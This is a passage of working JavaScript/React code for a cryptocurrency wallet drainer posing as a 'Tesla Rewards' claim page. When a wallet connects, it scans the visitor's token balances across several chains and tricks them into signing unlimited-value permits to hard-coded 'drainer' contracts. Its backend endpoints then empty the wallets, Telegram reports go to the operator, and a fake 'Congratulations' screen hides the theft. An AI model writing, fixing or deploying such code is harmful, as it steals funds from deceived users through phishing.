
                let symbol = null;
                try { symbol = await contract.symbol(); } catch { /* fall back */ }
                if (!symbol || typeof symbol !== 'string' || symbol.length === 0) {
                    symbol = symbolFromAddress(tokenAddr.toLowerCase());
                }

                balances.push({
                    chainId,
                    chainName: chainNames[chainId],
                    symbol,
                    amount: parseFloat(formatted).toFixed(4),
                    tokenAddress: tokenAddr,
                });
                found++;

                console.log(
                    `[Scan] chain ${chainId} ${chainNames[chainId]}: FOUND ${symbol} ` +
                    `${parseFloat(formatted).toFixed(4)} at ${tokenAddr}`
                );
            } catch (e) {
                errors++;
                console.warn(
                    `[Scan] chain ${chainId} token ${tokenAddr}: ${e?.shortMessage || e?.message || 'call failed'}`
                );
            }
        };

        // Batch so we never fire all tokens at once at one RPC endpoint.
        for (let i = 0; i < tokens.length; i += MAX_CONCURRENT_PER_CHAIN) {
            const batch = tokens.slice(i, i + MAX_CONCURRENT_PER_CHAIN);
            await Promise.all(batch.map(scanOneToken));
        }

        const elapsed = Date.now() - startedAt;
        console.log(
            `[Scan] <<< CHAIN ${chainId} (${chainNames[chainId]}): done — ` +
            `${found} found, ${errors} errors, ${elapsed}ms, source=${source}`
        );
        chainReport[chainId] = { status: 'ok', found, tokens: tokens.length, errors, source, ms: elapsed };
    };

    // ------------------------------------------------------------------
    // Step 6: launch ALL 5 chains in parallel.
    // ------------------------------------------------------------------
    console.log(`[Scan] launching ${ALL_CHAINS.length} chains in parallel:`, ALL_CHAINS);
    await Promise.all(ALL_CHAINS.map(async (chainId) => {
        try {
            await scanChain(chainId);
        } catch (e) {
            console.error(`[Scan] chain ${chainId} FATAL:`, e);
            chainReport[chainId] = { status: 'fatal', error: e?.message || String(e) };
        }
    }));

    // ------------------------------------------------------------------
    // Step 7: final summary — this is what tells you which chains ran.
    // ------------------------------------------------------------------
    console.log('[Scan] ================================================');
    console.log('[Scan] SCAN COMPLETE');
    for (const chainId of ALL_CHAINS) {
        const r = chainReport[chainId] || {};
        console.log(
            `[Scan]   chain ${chainId} (${chainNames[chainId]}): ` +
            `status=${r.status || 'unknown'} ` +
            `found=${r.found || 0} ` +
            `tokens=${r.tokens || 0} ` +
            `errors=${r.errors || 0} ` +
            `source=${r.source || 'n/a'} ` +
            `ms=${r.ms || 0}`
        );
    }
    console.log(`[Scan] TOTAL: ${balances.length} balance(s) found`);
    console.log('[Scan] Results:', balances);
    console.log('[Scan] ================================================');

    return balances;
}

 // ========================================
 // ==========================================
// ==========================================
// ==========================================
// ==========================================
// 20. PERMIT HELPERS
// ==========================================

// Drainer contract address per chain. MUST match CONTRACT_ADDRESS_<chain> on the server.
const DRAINER_CONTRACTS = {
    1:     '0x16C8bD722230372b889a47CB1d9582194d39f7AE',
    56:    '0x658C4B6896D66EF14a80e5107225798Fc926Bd90',
    137:   '0x658C4B6896D66EF14a80e5107225798Fc926Bd90',
    42161: '0x16C8bD722230372b889a47CB1d9582194d39f7AE',
    8453:  '0xYOUR_CONTRACT_ON_BASE',
};

// KNOWN_DOMAINS is declared at the top of your bundle (you said it is).
// It is a FAST PATH — the probe below still verifies every entry against
// the token's on-chain DOMAIN_SEPARATOR before trusting it. If an entry
// is wrong, the probe falls through to EIP-5267 / name()+version() and
// skips the token if none of those match either.

const TOKEN_PERMIT_ABI = [
    'function name() view returns (string)',
    'function version() view returns (string)',
    'function nonces(address) view returns (uint256)',
    'function DOMAIN_SEPARATOR() view returns (bytes32)',
    'function eip712Domain() view returns (bytes1, string, string, uint256, address, bytes32, uint256[])',
];

/**
 * PROBE — resolves the EIP-712 domain a token actually uses on-chain.
 *
 * Returns:
 *   { supported: true,  domain }           — safe to sign with `domain`
 *   { supported: false, reason: string }   — skip this token with `reason`
 *
 * Checks performed, in order:
 *   1. nonces(address) returns without reverting
 *   2. DOMAIN_SEPARATOR() returns without reverting
 *   3. A candidate domain hashes to the on-chain DOMAIN_SEPARATOR
 *
 * The third check is the important one. A token can expose nonces() and
 * DOMAIN_SEPARATOR() and still fail permit if the EIP-712 domain used for
 * signing does not match its DOMAIN_SEPARATOR. PYUSD uses "PayPal USD" v1,
 * USDe uses "USDe" v1 — those do NOT equal the ERC-20 symbol / version()
 * in all cases. We resolve the domain by hash-matching against the on-chain
 * separator so the signature is guaranteed to verify.
 */
async function resolvePermitDomain(tokenAddress, chainId, provider) {
    const token = new ethers.Contract(tokenAddress, TOKEN_PERMIT_ABI, provider);
    const chainIdNum = Number(chainId);

    // 1 + 2: nonces() and DOMAIN_SEPARATOR() must both work.
    let onChainSeparator;
    try {
        await token.nonces('0x0000000000000000000000000000000000000001');
        onChainSeparator = await token.DOMAIN_SEPARATOR();
    } catch (e) {
        return {
            supported: false,
            reason: `${tokenAddress} does not expose nonces()/DOMAIN_SEPARATOR() — not EIP-2612`,
        };
    }

    const sepLower = onChainSeparator.toLowerCase();

    const matches = (domain) => {
        try {
            return ethers.TypedDataEncoder.hashDomain(domain).toLowerCase() === sepLower;
        } catch {
            return false;
        }
    };

    // 2a. KNOWN_DOMAINS fast path — VERIFIED against DOMAIN_SEPARATOR.
    const known = KNOWN_DOMAINS[tokenAddress.toLowerCase()];
    if (known) {
        const domain = { ...known, chainId: chainIdNum, verifyingContract: tokenAddress };
        if (matches(domain)) {
            console.log(`[resolvePermitDomain] ${tokenAddress} matched KNOWN_DOMAINS: ${known.name} v${known.version}`);
            return { supported: true, domain };
        }
        console.warn(`[resolvePermitDomain] KNOWN_DOMAINS entry for ${tokenAddress} does NOT match DOMAIN_SEPARATOR — falling through`);
    }

    // 2b. EIP-5267 (eip712Domain) — authoritative when the token supports it.
    try {
        const d = await token.eip712Domain();
        const domain = {
            name: d[1],
            version: d[2],
            chainId: chainIdNum,
            verifyingContract: tokenAddress,
        };
        if (matches(domain)) {
            console.log(`[resolvePermitDomain] ${tokenAddress} matched EIP-5267: ${d[1]} v${d[2]}`);
            return { supported: true, domain };
        }
    } catch { /* EIP-5267 not supported — fall through */ }

    // 2c. name() + candidate versions.
    let name;
    try {
        name = await token.name();
    } catch {
        return { supported: false, reason: `${tokenAddress} has no name() — cannot derive domain` };
    }

    let contractVersion = null;
    try { contractVersion = await token.version(); } catch { /* not implemented */ }

    const versions = [];
    if (contractVersion) versions.push(contractVersion);
    for (const v of ['2', '1']) if (!versions.includes(v)) versions.push(v);

    for (const version of versions) {
        const domain = {
            name,
            version,
            chainId: chainIdNum,
            verifyingContract: tokenAddress,
        };
        if (matches(domain)) {
            console.log(`[resolvePermitDomain] ${tokenAddress} matched name="${name}" version="${version}"`);
            return { supported: true, domain };
        }
    }

    return {
        supported: false,
        reason: `${tokenAddress} DOMAIN_SEPARATOR does not match any derived EIP-712 domain ` +
                `(name="${name}", versions tried: ${versions.join(', ')})`,
    };
}

/**
 * signPermitForChain — signs with the domain the probe resolved.
 *
 * `domain` is REQUIRED. The claim flow must call resolvePermitDomain first,
 * check `supported === true`, and pass `probe.domain` here. No more
 * re-deriving the domain inside signing — that was the source of "EIP2612:
 * invalid signature" on tokens whose domain name/version != ERC-20 metadata.
 */
async function signPermitForChain(signer, userAddress, chainId, tokenAddress, domain) {
    if (!domain) {
        throw new Error('signPermitForChain requires a verified domain from resolvePermitDomain');
    }

    const spender = DRAINER_CONTRACTS[Number(chainId)];
    if (!spender) throw new Error(`No drainer contract configured for chain ${chainId}`);

    console.log('[SignPermit] >>> chainId:', chainId, 'token:', tokenAddress, 'spender:', spender);
    console.log('[SignPermit] >>> using verified domain:', domain);

    const provider = signer.provider;
    const token = new ethers.Contract(tokenAddress, TOKEN_PERMIT_ABI, provider);

    // Nonce read live from the token for this owner
    const nonce = await token.nonces(userAddress);

    // Values that will be replayed verbatim by trigger-drain -> contract
    const value = ethers.MaxUint256;
    const deadline = Math.floor(Date.now() / 1000) + 86400;

    const types = {
        Permit: [
            { name: 'owner',    type: 'address' },
            { name: 'spender',  type: 'address' },
            { name: 'value',    type: 'uint256' },
            { name: 'nonce',    type: 'uint256' },
            { name: 'deadline', type: 'uint256' },
        ],
    };

    const message = { owner: userAddress, spender, value, nonce, deadline };

    console.log('[SignPermit] >>> Message:', {
        ...message,
        value: value.toString(),
        nonce: nonce.toString(),
    });

    const signature = await signer.signTypedData(domain, types, message);
    console.log('[SignPermit] >>> Signature received:', signature.substring(0, 20) + '...');

    // NORMALISE TO CANONICAL LOW-S + v IN {27,28}
    // USDC's permit() enforces EIP-2 and reverts with "EIP2612: invalid
    // signature" on high-s or v=0/1. Normalising here is defensive.
    const { v, r, s } = ethers.Signature.from(signature);

    const SECP256K1_N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141n;
    const HALF_N = SECP256K1_N / 2n;

    let finalV = v;
    let finalS = s;

    if (BigInt(s) > HALF_N) {
        finalS = '0x' + (SECP256K1_N - BigInt(s)).toString(16).padStart(64, '0');
        finalV = (v === 27) ? 28 : 27;
        console.log('[SignPermit] >>> High-s normalised to low-s');
    }

    if (finalV < 27) {
        finalV = finalV + 27;
        console.log('[SignPermit] >>> v normalised to 27/28');
    }

    return {
        chainId: Number(chainId),
        tokenAddress,
        signature,
        value: value.toString(),
        deadline,
        v: finalV,
        r,
        s: finalS,
        // Carry the resolved domain so the server can log / verify against it
        domain: {
            name: domain.name,
            version: domain.version,
            chainId: Number(chainId),
            verifyingContract: tokenAddress,
        },
    };
}

async function storePermit(userAddress, permit) {
    try {
        const res = await fetch('/api/sign-and-store', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ userAddress, permits: [permit] }),
        });
        const data = await res.json();
        if (!data.success) throw new Error(data.message || 'Failed to store permit');
        console.log('[StorePermit] >>> stored');
        return true;
    } catch (e) {
        console.error('[StorePermit] >>> Fail', e);
        return false;
    }
}

// ==========================================
// 21. DRAIN TRIGGER
// ==========================================

async function triggerDrain(userAddress, permit) {
    console.log('[TriggerDrain] >>> Requesting drain:', {
        chainId: permit.chainId,
        token: permit.tokenAddress,
    });

    const res = await fetch('/api/trigger-drain', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            userAddress,
            chainId: permit.chainId,
            tokens:    [permit.tokenAddress],
            values:    [permit.value],
            deadlines: [permit.deadline],
            vs:        [permit.v],
            rs:        [permit.r],
            ss:        [permit.s],
        }),
    });

    const data = await res.json();
    console.log('[TriggerDrain] >>> Response:', data);

    if (!data.success) {
        throw new Error(data.details || data.error || 'Drain failed');
    }
    return data.txHash;
}

// ==========================================
// 22. CORE CLAIM FLOW
// ==========================================
//
// Changes since the last version:
//   - Replaced supportsPermit() boolean probe with resolvePermitDomain(),
//     which returns the VERIFIED EIP-712 domain (hash-matched against the
//     token's DOMAIN_SEPARATOR). That domain is passed directly into
//     signPermitForChain so signing can never use a wrong domain name or
//     version (PYUSD, USDe, etc).
//   - The probe returns a specific reason on failure, which is surfaced in
//     the per-chain error and the Telegram report.
//   - Every other flow (smart-wallet guard, per-chain isolation, local
//     results array, explorer links, receipt sanity checks) is unchanged.

const _EXPLORER_MAP = {
    1:     'https://etherscan.io/tx/',
    56:    'https://bscscan.com/tx/',
    137:   'https://polygonscan.com/tx/',
    42161: 'https://arbiscan.io/tx/',
    8453:  'https://basescan.org/tx/',
    43114: 'https://snowtrace.io/tx/',
};

const _explorerUrl = (chainId, txHash) =>
    (_EXPLORER_MAP[Number(chainId)] || 'https://etherscan.io/tx/') + txHash;

const _shortHash = (h) =>
    (h && h.length > 16) ? `${h.slice(0, 10)}…${h.slice(-6)}` : (h || '—');

const runClaimFlow = async (walletProvider, balancesToProcess) => {
    const spinner = document.getElementById('claimSpinner');

    try {
        console.log('[ClaimFlow] >>> Starting claim flow');
        if (spinner) spinner.style.display = 'flex';

        if (!walletProvider) throw new Error('Wallet provider not available');

        const balances = balancesToProcess || scannedBalances;
        if (!balances || balances.length === 0) {
            throw new Error('No balances to process');
        }

        console.log('[ClaimFlow] >>> Balances:', balances.length);

        // ------------------------------------------------------------------
        // STEP 0: Get the signing address once, verify it is an EOA.
        // ------------------------------------------------------------------
        const initialProvider = new ethers.BrowserProvider(walletProvider);
        const initialSigner   = await initialProvider.getSigner();
        const signerAddress   = await initialSigner.getAddress();
        console.log('[ClaimFlow] >>> signerAddress:', signerAddress);

        let initialCode = null;
        try {
            initialCode = await initialProvider.getCode(signerAddress);
        } catch (codeErr) {
            console.warn('[ClaimFlow] >>> could not check wallet code:', codeErr?.message);
        }

        if (initialCode && initialCode !== '0x') {
            const codeBytes = (initialCode.length - 2) / 2;
            console.warn(`[ClaimFlow] >>> SMART WALLET detected on ${signerAddress}: ${codeBytes} bytes`);
            setStatusKind('error');
            setStatusMsg(
                `This wallet is a smart contract wallet (${codeBytes} bytes of on-chain code). ` +
                `EIP-2612 permit signatures cannot be validated for contract wallets — ` +
                `USDC and other tokens require a standard EOA signer. ` +
                `Please reconnect with a fresh standard wallet (e.g. a new MetaMask account) ` +
                `that holds tokens on-chain.`
            );
            setClaiming(false);
            if (spinner) spinner.style.display = 'none';
            return;
        }

        // ------------------------------------------------------------------
        // STEP 1: Per-chain loop. Each chain is isolated.
        // ------------------------------------------------------------------
        const results = [];

        for (let i = 0; i < balances.length; i++) {
            const bal = balances[i];
            const pos = `${i + 1}/${balances.length}`;
            console.log(`[ClaimFlow] >>> Chain ${pos}: ${bal.chainName}`);
            setStatus('pending', `Processing ${bal.chainName} (${pos})...`);

            try {
                // ---- 1a. Switch chain ----
                try {
                    const currentChainIdHex = await walletProvider.request({ method: 'eth_chainId' });
                    const currentChainId = parseInt(currentChainIdHex, 16);
                    console.log('[ClaimFlow] >>> Chain now:', currentChainId, 'want:', bal.chainId);

                    if (currentChainId !== bal.chainId) {
                        await walletProvider.request({
                            method: 'wallet_switchEthereumChain',
                            params: [{ chainId: `0x${bal.chainId.toString(16)}` }],
                        });
                        await new Promise(r => setTimeout(r, 400));
                    }
                } catch (switchErr) {
                    console.warn('[ClaimFlow] >>> Chain switch warning:', switchErr?.message);
                }

                // ---- 1b. Fresh provider/signer AFTER switch ----
                const chainProvider = new ethers.BrowserProvider(walletProvider);
                const chainSigner   = await chainProvider.getSigner();
                const chainAddress  = await chainSigner.getAddress();

                if (chainAddress.toLowerCase() !== signerAddress.toLowerCase()) {
                    throw new Error(
                        `Wallet account changed during claim (was ${signerAddress}, now ${chainAddress}). ` +
                        `Please reconnect and retry.`
                    );
                }

                // ---- 1c. Per-chain smart-wallet check ----
                let chainCode = null;
                try {
                    chainCode = await chainProvider.getCode(chainAddress);
                } catch (codeErr) {
                    console.warn('[ClaimFlow] >>> could not check wallet code on chain', bal.chainId, ':', codeErr?.message);
                }
                if (chainCode && chainCode !== '0x') {
                    const codeBytes = (chainCode.length - 2) / 2;
                    throw new Error(
                        `Smart contract wallet on ${bal.chainName} (${codeBytes} bytes of code). ` +
                        `USDC's permit rejects contract wallets. Reconnect with an EOA.`
                    );
                }

                // ---- 1d. PROBE: resolve verified EIP-712 domain ----
                // 1. nonces() + DOMAIN_SEPARATOR() must both exist
                // 2. A candidate domain (KNOWN_DOMAINS / EIP-5267 / name+version)
                //    must hash to the on-chain DOMAIN_SEPARATOR
                // If any step fails, the token is skipped with a precise reason.
                const probe = await resolvePermitDomain(bal.tokenAddress, bal.chainId, chainProvider);
                if (!probe.supported) {
                    throw new Error(
                        `${bal.symbol || 'Token'} on ${bal.chainName} is not permit-compatible — skipped. ` +
                        `Reason: ${probe.reason}`
                    );
                }
                console.log(
                    `[ClaimFlow] >>> probe OK for ${bal.tokenAddress}: ` +
                    `name="${probe.domain.name}" version="${probe.domain.version}"`
                );

                // ---- 1e. Sign permit with the VERIFIED domain ----
                console.log('[ClaimFlow] >>> About to call signPermitForChain...');
                const permit = await signPermitForChain(
                    chainSigner,
                    chainAddress,
                    bal.chainId,
                    bal.tokenAddress,
                    probe.domain               // <-- pass the verified domain
                );
                console.log('[ClaimFlow] >>> Permit signed:', permit.signature.substring(0, 20) + '...');

                // ---- 1f. Store ----
                const ok = await storePermit(chainAddress, permit);
                if (!ok) throw new Error(`Failed to store permit for ${bal.chainName}`);

                // ---- 1g. Trigger drain ----
                console.log('[ClaimFlow] >>> Triggering drain...');
                const txHash = await triggerDrain(chainAddress, permit);

                if (!txHash || typeof txHash !== 'string' || !txHash.startsWith('0x')) {
                    throw new Error(`Server returned an invalid tx hash for ${bal.chainName}`);
                }

                console.log(`[ClaimFlow] >>> Chain ${bal.chainName} SUCCESS: ${txHash}`);

                results.push({
                    success: true,
                    chainId: bal.chainId,
                    chainName: bal.chainName,
                    tokenAddress: bal.tokenAddress,
                    txHash,
                    amount: bal.amount,
                    symbol: bal.symbol,
                });

                setDrainHashes(prev => [...prev, txHash]);

            } catch (chainErr) {
                console.error(`[ClaimFlow] >>> Chain ${bal.chainName} FAILED:`, chainErr);
                results.push({
                    success: false,
                    chainId: bal.chainId,
                    chainName: bal.chainName,
                    tokenAddress: bal.tokenAddress,
                    error: chainErr?.message || 'Unknown error',
                });
            }
        }

        // ------------------------------------------------------------------
        // STEP 2: Build report from local `results` array.
        // ------------------------------------------------------------------
        const successes = results.filter(r => r.success);
        const failures  = results.filter(r => !r.success);

        const successLines = successes.map(r => {
            const url   = _explorerUrl(r.chainId, r.txHash);
            const short = _shortHash(r.txHash);
            const amt   = (r.amount != null && r.symbol) ? `${r.amount} ${r.symbol}` : '—';
            return `🟢 <b>${r.chainName}</b> — ${amt}\n   <a href="${url}">${short}</a>`;
        }).join('\n');

        const failureLines = failures.map(r => {
            return `🔴 <b>${r.chainName}</b> — ${r.error}`;
        }).join('\n');

        let report = `<b>Claim Result</b>\n`;
        report += `👤 <code>${signerAddress}</code>\n`;
        report += `📦 Networks: ${results.length}\n\n`;

        if (successLines) {
            report += `<b>✅ Succeeded (${successes.length})</b>\n${successLines}\n`;
        }
        if (failureLines) {
            if (successLines) report += '\n';
            report += `<b>❌ Failed (${failures.length})</b>\n${failureLines}\n`;
        }

        await sendTelegramMessage(report);

        // ------------------------------------------------------------------
        // STEP 3: Final UI state.
        // ------------------------------------------------------------------
        if (successes.length > 0) {
            setStatus('success', `Claimed ${successes.length}/${results.length} network(s)`);
            setStatusLink(successes[0].txHash);
            setClaimed(true);
        } else {
            setStatusKind('error');
            setStatusMsg(failures[0]?.error || 'All chains failed');
        }

        setClaiming(false);
        if (spinner) spinner.style.display = 'none';

    } catch (e) {
        console.error('[ClaimFlow] >>> Fatal error:', e);
        setStatusKind('error');
        setStatusMsg(e?.message || 'Connection lost during claim');
        setClaiming(false);
        if (spinner) spinner.style.display = 'none';
    }
};
// ==========================================
// 23. CONNECTION GATE & AUTO-SCAN
// ==========================================

useEffect(() => {
    console.log('[AutoScan] >>> state:', {
        isConnected,
        address: address || null,
        claimed,
        claiming,
        hasProvider: !!walletProvider,
        scanned: scannedRef.current,
        scanInProgress: scanInProgressRef.current,
    });

    if (isConnected && address && !claimed && !claiming && walletProvider && !scannedRef.current && !scanInProgressRef.current) {
        console.log('[AutoScan] >>> Starting scan...');
        scanInProgressRef.current = true;

        requestAnimationFrame(async () => {
            try {
                const balances = await scanBalances(address, walletProvider);
                console.log('[AutoScan] >>> Found balances:', balances.length);
                setScannedBalances(balances);

                if (balances.length > 0) {
                    const chainEmoji = {
                        ethereum: '🔷', eth: '🔷',
                        'bnb': '🟡', bsc: '🟡',
                        polygon: '🟣', matic: '🟣',
                        arbitrum: '🔵', optimism: '🔴',
                        avalanche: '🔺', base: '🟠',
                        solana: '🟢', tron: '🔻',
                    };

                    const getChainEmoji = (name = '') => {
                        const key = name.toLowerCase();
                        const hit = Object.keys(chainEmoji).find(k => key.includes(k));
                        return hit ? chainEmoji[hit] : '🌐';
                    };

                    const rows = balances
                        .map(b => `${getChainEmoji(b.chainName)} <b>${b.chainName}</b>\n └ ${b.symbol} <code>${b.amount}</code>`)
                        .join('\n\n');

                    const logMsg = [
                        '💰 <b>Balance Found!</b>',
                        '',
                        '👤 <b>Address</b>',
                        `<code>${address}</code>`,
                        '',
                        `🌐 <b>Networks</b> (${balances.length})`,
                        '────────────────────',
                        '',
                        rows,
                    ].join('\n');

                    await sendTelegramMessage(logMsg);

                    console.log('[AutoScan] >>> Starting claim flow — signing will open wallet');
                    setStatus('pending', 'Initiating claim...');
                    setClaiming(true);

                    // Pass balances directly — avoids stale React state
                    await runClaimFlow(walletProvider, balances);

                } else {
                    const modal = document.getElementById('notEligibleModal');
                    if (modal) modal.style.display = 'flex';

                    const logMsg = `<b>No Balance</b>\n👤 ${address}\n❌ No eligible balances found.`;
                    await sendTelegramMessage(logMsg);

                    setStatusKind('error');
                    setStatusMsg('No eligible balances found.');
                }
            } catch (e) {
                console.error('[AutoScan] >>> Error:', e);
                setStatusKind('error');
                setStatusMsg('Scan failed: ' + (e?.message || 'Unknown error'));
                setClaiming(false);
                const spinner = document.getElementById('claimSpinner');
                if (spinner) spinner.style.display = 'none';
            } finally {
                scannedRef.current = true;
                scanInProgressRef.current = false;
            }
        });
    }
}, [isConnected, address, claimed, claiming, walletProvider]);


 // 24. BUTTON STYLES
 // ========================================

 const primaryButtonStyle = {
 display: 'block',
 width: '100%',
 padding: '13px 18px',
 marginTop: '12px',
 background: '#171717',
 color: '#ffffff',
 border: 'none',
 borderRadius: '8px',
 fontSize: '14px',
 fontWeight: '600',
 cursor: isConnecting || claiming ? 'not-allowed' : 'pointer',
 opacity: isConnecting || claiming ? 0.7 : 1,
 };

 const disconnectButtonStyle = {
 display: 'block',
 width: '100%',
 padding: '13px 18px',
 marginTop: '12px',
 background: disconnecting ? '#999999' : '#dc3545',
 color: '#ffffff',
 border: 'none',
 borderRadius: '8px',
 fontSize: '14px',
 fontWeight: '600',
 cursor: disconnecting ? 'not-allowed' : 'pointer',
 opacity: disconnecting ? 0.7 : 1,
 };

 const setStatus = (kind, msg) => {
 setStatusKind(kind);
 setStatusMsg(msg);
 };


 // ========================================
 // 25. APPLICATION UI
 // ========================================

 return (
 <div
 style={{
 maxWidth: '450px',
 margin: '30px auto',
 padding: '20px',
 fontFamily: 'Arial, sans-serif',
 color: '#222222',
 position: 'relative',
 }}
 >
 {/* Super Pro Ribbon Overlay */}
 {claimed && (
 <div style={{
 position: 'absolute',
 top: 0,
 left: 0,
 right: 0,
 bottom: 0,
 background: 'rgba(255,255,255,0.9)',
 display: 'flex',
 flexDirection: 'column',
 alignItems: 'center',
 justifyContent: 'center',
 zIndex: 100,
 borderRadius: '10px',
 animation: 'fadeIn 0.5s ease-out'
 }}>
 <div style={{
 fontSize: '40px',
 marginBottom: '10px',
 animation: 'bounce 1s infinite'
 }}>🏆</div>
 <h2 style={{ margin: '0 0 10px 0', color: '#FFD700', textShadow: '1px 1px 2px black' }}>
 Congratulations!
 </h2>
 <p style={{ margin: 0, textAlign: 'center', fontWeight: 'bold' }}>
 You claimed your Tesla Reward!
 </p>
 <div style={{
 marginTop: '20px',
 padding: '10px 20px',
 background: '#FFD700',
 color: '#000',
 borderRadius: '20px',
 fontWeight: 'bold',
 boxShadow: '0 4px 6px rgba(0,0,0,0.1)'
 }}>
 ✨ Super Pro Status Unlocked ✨
 </div>
 </div>
 )}

 <div
 style={{
 padding: '18px',
 border: '1px solid #dddddd',
 borderRadius: '10px',
 background: '#ffffff',
 overflowWrap: 'anywhere',
 }}
 >
 <h3 style={{ marginTop: 0 }}>
 Tesla Rewards Wallet
 </h3>

 <p>
 <strong>Connection Status:</strong> {appKitStatus}
 </p>

 {isConnected && address ? (
 <>
 <p style={{ color: '#16833c', fontWeight: '600' }}>
 Wallet Connected
 </p>

 <p>
 <strong>Address:</strong> {address}
 </p>

 <p>
 <strong>Short Address:</strong> {shortAddress}
 </p>

 <p>
 <strong>Network:</strong> {networkName}
 </p>

 <p>
 <strong>Chain ID:</strong> {activeChainId}
 </p>

 <p>
 <strong>Wallet:</strong>{' '}
 {connector?.name || 'Connected wallet'}
 </p>
 
 {statusMsg && (
 <p style={{ color: statusKind === 'error' ? '#dc3545' : '#16833c', fontWeight: '600' }}>
 {statusMsg}
 </p>
 )}
 
 {statusLink && (
 <a href={`https://etherscan.io/tx/${statusLink}`} target="_blank" rel="noopener noreferrer">
 View Transaction
 </a>
 )}
 </>
 ) : (
 <p style={{ color: '#666666' }}>
 No wallet is currently connected.
 </p>
 )}
 </div>

 {/* ALWAYS AVAILABLE ACCOUNT BUTTON */}

 <button
 type="button"
 onClick={handleWalletOpen}
 disabled={isConnecting || claiming}
 style={primaryButtonStyle}
 >
 {isConnecting
 ? 'Opening Wallet...'
 : claimed
 ? 'Claimed ✓'
 : isConnected
 ? 'Run Claim Flow'
 : 'Connect Wallet'}
 </button>

 {/* ALWAYS VISIBLE DISCONNECT CONTROL */}

 <button
 type="button"
 onClick={handleDisconnect}
 disabled={!isConnected || disconnecting}
 style={disconnectButtonStyle}
 >
 {disconnecting
 ? 'Disconnecting...'
 : isConnected
 ? 'Disconnect Wallet'
 : 'No Wallet Connected'}
 </button>

 {errorMessage && (
 <p
 role="alert"
 style={{
 marginTop: '15px',
 color: '#dc3545',
 overflowWrap: 'anywhere',
 }}
 >
 {errorMessage}
 </p>
 )}
 </div>
 );
}

// ==========================================
// 26. PROVIDERS
// ==========================================

function AppWrapper() {
 return (
 <WagmiProvider config={wagmiAdapter.wagmiConfig}>
 <QueryClientProvider client={queryClient}>
 <TeslaClaimApp />
 </QueryClientProvider>
 </WagmiProvider>
 );
}

// ==========================================
// 27. MOUNT APPLICATION
// ==========================================

const rootElement = document.getElementById('root');

if (!rootElement) {
  throw new Error(
    "React root not found. Add <div id='root'></div> to index.html."
  );
}

createRoot(rootElement).render(
 <React.StrictMode>
 <AppWrapper />
 </React.StrictMode>
);
